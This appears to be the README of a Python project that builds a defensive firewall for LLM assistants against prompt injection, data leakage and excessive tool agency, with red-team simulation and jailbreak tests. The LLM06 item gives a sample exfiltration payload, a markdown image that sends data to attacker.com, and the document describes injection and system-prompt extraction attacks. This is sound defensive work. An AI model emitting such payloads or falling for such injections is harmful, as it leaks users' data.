# Secure AI Firewall System

A production-grade, enterprise-ready **Secure AI Assistant & Firewall System** written in Python 3.12. The system demonstrates advanced Large Language Model (LLM) security, real-time threat detection, output sanitization, and safe agentic tool execution, specifically mapping to and mitigating the **OWASP Top 10 LLM Security Risks**.

---

## System Architecture & Defense-in-Depth

The architecture intercepts all inputs and outputs through a multi-stage security gateway:

```
[ User Prompt ]
      │
      ▼
┌─────────────────────────────────────────────────────────────────┐
│                    1. LLM GATEWAY (PRE-PROCESS)                 │
│  - PII Detection: Emails, Aadhaar, Credit Cards, Secrets        │
│  - Prompt Injection Scanner: Keyword matching, Structural tags  │
│  - Policy Engine: ALLOW/BLOCK category rules                    │
│  - Threat Classifier: Categorizes into SAFE/SUSPICIOUS/MALICIOUS│
└────────────────────────────────┬────────────────────────────────┘
                                 │
                        [ Safe / Suspicious ]
                                 │
                                 ▼
┌─────────────────────────────────────────────────────────────────┐
│                    2. SECURE WRAPPED AGENT                      │
│  - XML tag framing & Sandwich prompt context shielding          │
│  - Simulated vulnerable LLM (obeying jailbreaks if exposed)     │
└────────────────────────────────┬────────────────────────────────┘
                                 │
                     [ Optional Tool Call Signal ]
                                 │
                                 ▼
┌─────────────────────────────────────────────────────────────────┐
│                    3. SANDBOXED TOOL EXECUTOR                   │
│  - Strict CLI command injection regex checks                    │
│  - Directory containment checks (blocks path traversal)         │
│  - Strict Allowed Tools whitelist policy                        │
└────────────────────────────────┬────────────────────────────────┘
                                 │
                        [ Raw LLM Output ]
                                 │
                                 ▼
┌─────────────────────────────────────────────────────────────────┐
│                    4. GATEWAY FILTER (POST-PROCESS)             │
│  - PII Leakage Check & Redaction                                │
│  - Exfiltration Block: Strip markdown images & external URLs    │
│  - System Prompt Leakage Protection: Catch extraction attempts  │
└────────────────────────────────┬────────────────────────────────┘
                                 │
                                 ▼
                         [ Sanitized Output ]
```

### Mitigation of OWASP LLM Top 10

1. **LLM01: Prompt Injection**: Defended using keyword/structural/base64 detection in the Pre-Processor, XML-tag framing, and the Sandwich Prompt structure in the Prompt Engine.
2. **LLM02: Insecure Output Handling**: Mitigated by running the Response Filter to redact and restrict generated scripts or markdown assets before rendering.
3. **LLM06: Sensitive Data Liveliness (Exfiltration)**: Defended via the Response Filter blocking automatic external requests (e.g. markdown image pixels `![exfil](http://attacker.com/leak?data=...)`).
4. **LLM08: Excessive Agency**: Mitigated by restricting tools to an explicit allowlist, checking for shell execution characters, and checking file boundaries to prevent directory traversal.

---

## File Structure

```text
security-ai-system/
│
├── config/
│   └── settings.py              # Configuration thresholds and allowlists
│
├── core/
│   ├── prompt_engine.py         # Sandbox prompt wraps (Sandwich prompt)
│   ├── tool_executor.py         # Sandboxed math, file, and weather tools
│   ├── response_filter.py       # Exfiltration and system prompt leak blockers
│   └── llm_gateway.py           # Core gateway manager & logger
│
├── security/
│   ├── pii_detector.py          # Regex PII scanner (email, phone, cards, secrets)
│   ├── prompt_injection_detector.py # Structural, base64 and keyword scanner
│   ├── policy_engine.py         # ALLOW/BLOCK rule evaluator
│   ├── content_filter.py        # Profanity and self-harm scanner
│   └── threat_classifier.py     # Aggregates scores into threat profile
│
├── agents/
│   ├── secure_agent.py          # Stateful chatbot wrapper
│   ├── red_team_agent.py        # Adversarial attack simulator
│   └── blue_team_agent.py       # Log audit and auto-configuration agent
│
├── evaluations/
│   ├── jailbreak_tests.json     # Test cases database (threats and benigns)
│   ├── security_metrics.py      # Calculations for KPI reporting
│   └── attack_tests.py          # Execution runner compiling compliance report
│
├── tests/
│   ├── test_injection.py        # Pytest injection unit tests
│   ├── test_pii_leakage.py      # Pytest PII masking unit tests
│   └── test_policy.py           # Pytest policy engine unit tests
│
├── logs/                        # Storage folder for audit and security logs
├── requirements.txt             # Project dependencies
├── main.py                      # CLI console launcher
└── README.md                    # Project documentation
```

---

## Installation & Setup

1. **Prerequisites**: Ensure you have Python 3.12+ installed.
2. **Install Dependencies**:
   ```bash
   pip install -r requirements.txt
   ```

---

## How to Run

The system provides three operational modes via the `main.py` CLI:

### 1. Interactive Chat Console (Real-time Firewall Logs)
Engage in a live conversation with the secure chatbot. You will see real-time log details, tool executions, and threat alerts.
```bash
python main.py --mode interactive
```

### 2. Run Automated Evaluation Suite (Compliance Report)
Executes the firewall against the test database of 15 adversarial and benign scenarios, generating a compliance report in `logs/security_report.md` and logging summary statistics.
```bash
python main.py --mode evaluate
```

### 3. Red Team vs. Blue Team Attack Simulation
Simulates a multi-agent attack scenario: the Red Team generates and launches attacks at the firewall, then the Blue Team analyzes the logs and suggests configurations to improve policies.
```bash
python main.py --mode simulation
```

### 4. Run Pytest Suite
To run all unit tests for prompt injection, PII masking, and policy evaluations:
```bash
pytest tests/
```
